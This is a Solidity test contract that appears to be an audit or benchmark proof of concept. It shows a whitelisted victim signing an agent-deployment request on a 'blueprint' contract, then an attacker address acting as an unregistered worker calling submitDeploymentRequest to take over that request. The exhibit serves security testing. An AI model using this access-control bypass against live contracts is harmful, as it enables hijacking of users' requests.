// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_149_L07_r1 is ExhibitHarness {
    uint256 private constant VICTIM_PK = 0xA11CE;
    address private constant ATTACKER = address(0xBAD);

    function _createWhitelistedRequest(MockERC721 nft, bytes32 pid, uint256 tokenId)
        private
        returns (bytes32 requestID)
    {
        address victim = vm.addr(VICTIM_PK);
        blueprint.addWhitelistAddress(victim);
        nft.mint(victim, tokenId);

        string memory proposal = "proposal";
        string memory serverURL = "https://server";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(victim);
        requestID = blueprint.createAgentWithWhitelistUsersWithSig(
            pid, proposal, address(0), serverURL, tokenId, sig
        );
    }

    function exploit() internal override {
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address victim = vm.addr(VICTIM_PK);
        _victim(victim);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        bytes32 pid = bytes32(uint256(1));
        bytes32 req = _createWhitelistedRequest(nft, pid, 1);

        bytes memory data = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pid, req
        );
        bool ok = _bypass("unregisteredWorkerPicksUpWhitelistedRequest", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, address assigned) = blueprint.requestDeploymentStatus(req);
        assertTrue(assigned != address(0), "no worker assigned");
    }
}
